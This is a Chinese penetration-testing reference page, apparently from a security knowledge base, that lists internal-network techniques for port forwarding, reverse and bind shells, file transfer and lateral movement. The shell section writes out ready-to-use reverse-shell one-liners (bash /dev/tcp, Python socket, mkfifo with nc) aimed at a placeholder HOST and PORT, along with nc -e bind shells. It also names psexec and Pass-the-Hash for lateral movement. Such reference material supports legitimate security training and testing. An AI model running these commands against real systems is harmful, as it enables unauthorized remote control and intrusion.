综合技巧
========================================

本节导学
----------------------------------------

这一页是内网作业的"工具箱清单"：把端口转发、反弹与正向 shell、文件传输、远程执行四类常用手段各按平台列一遍，并给出选型判据。它不替代 ``tunnel`` 与 ``lateral`` 的系统讲解，而是在你"知道要做什么、只想找一个能用的命令"时提供直达入口。前置知识是 ``network/tcp`` 与 ``basic/code/shell`` 的重定向。

使用方式与判据
----------------------------------------

- 只缺一个服务的连通性：用端口转发（``lcx``、``netsh``、``iptables``、``ssh -L``），别上代理。
- 需要扫网段或跑多种协议：用 SOCKS 代理（``proxychains``、``xsocks``）加全连接扫描。
- 只能走 HTTP 且权限很低：用 HTTP 隧道（``tunna``、``reGeorg``）承载转发与代理。
- 要一条能执行命令的通道：反弹 shell 优先，入方向被封时不要考虑正向 shell。
- 要在两台主机之间搬文件：先看有没有 ``python`` 或 ``wget``，再退回 ``nc`` 与 ``base64``。
- 要在 Windows 上远程执行：优先系统自带能力（``schtasks``、``wmic``、WinRM），减少落地文件。

端口转发
----------------------------------------

- Windows 侧：``lcx``\ （端口转发与反弹）、``netsh interface portproxy``\ （系统自带，无需落地工具）。
- Linux 侧：``portmap``、``iptables`` 的 DNAT/REDIRECT 规则。
- socket 代理：Windows 用 ``xsocks``，Linux 用 ``proxychains`` 配合任意程序。
- 基于 HTTP 的转发与代理（低权限场景）：``tunna`` 做端口转发，``reGeorg`` 做 socks 代理。
- ssh 通道：``ssh -L`` 本地转发、``ssh -R`` 反向转发、``ssh -D`` 动态 socks。

::

    # Linux：把本机 8080 转发到内网 TARGET 的 80
    iptables -t nat -A PREROUTING -p tcp --dport 8080 -j DNAT --to-destination TARGET:80
    # Windows：同样的效果，系统自带
    netsh interface portproxy add v4tov4 listenport=8080 connectaddress=TARGET connectport=80
    # ssh：本地转发 + 动态代理
    ssh -L 13306:TARGET:3306 -D 1080 USER@HOST -N -f

获取 shell
----------------------------------------

- 常规反弹 shell（三选一，按目标上有什么解释器决定）。

::

    bash -i >& /dev/tcp/HOST/PORT 0>&1

    python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("HOST",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

    rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc HOST PORT >/tmp/f

- 突破防火墙的 icmp shell：把命令与回显封在 ICMP 载荷里，需两端都有对应工具。
- 正向 shell（目标主动监听，攻方连入，适用于入方向可达的场景）。

::

    nc -e /bin/sh -lp PORT
    nc.exe -e cmd.exe -lp PORT

内网文件传输
----------------------------------------

- Windows 侧：``powershell`` 的 ``Invoke-WebRequest``、``vbs`` 脚本、``bitsadmin``、文件共享、``telnet`` 接收、``hta``。
- Linux 侧：``python3 -m http.server``、``wget``/``curl``、``tar`` 加 ``ssh`` 直传、DNS 隧道搬运小文件。
- 免落地搬运：``powershell`` 把 exe 转成 txt 再在目标上转回 exe，绕过只允许文本上传的限制。

::

    # 传文件：攻方起服务，目标拉取
    python3 -m http.server PORT
    wget http://HOST:PORT/FILE -O /tmp/FILE
    # 直接对传：不落地中间文件
    tar cz /path/to/dir | ssh USER@TARGET 'tar xz -C /tmp'
    # Windows 侧
    powershell -c "Invoke-WebRequest http://HOST:PORT/FILE -OutFile C:\Users\USER\FILE"

远程连接与执行
----------------------------------------

- 计划任务与服务：``at``、``schtasks``、``SC`` 创建服务执行。
- 远程过程调用：``psexec``、``smbexec``、``wmiexec.vbs``、``wmic``、``powershell remoting``。
- 共享与劫持：``SMB`` 加 ``MOF``、``DLL Hijack``；``Pass-the-Hash`` 配合 ``compmgmt.msc``。

最小验证
----------------------------------------

- 转发是否生效：``nc -vz 127.0.0.1 8080`` 与 ``ss -lntp | grep 8080`` 各看一次。
- shell 是否真到手：先 ``id`` 再 ``pwd``，两条都有输出才算通道可用。
- 文件是否完整：传完立刻比哈希，``sha256sum FILE`` 两端对齐。
- 失败先查三件事：出方向是否允许该端口、目标是否有对应解释器或工具、命令里的引号是否被 shell 吃掉。

参考链接
----------------------------------------

- `GTFOBins <https://gtfobins.github.io/>`_
- `LOLBAS <https://lolbas-project.github.io/>`_
- `PayloadsAllTheThings <https://github.com/swisskyrepo/PayloadsAllTheThings>`_
- `RevShells <https://www.revshells.com/>`_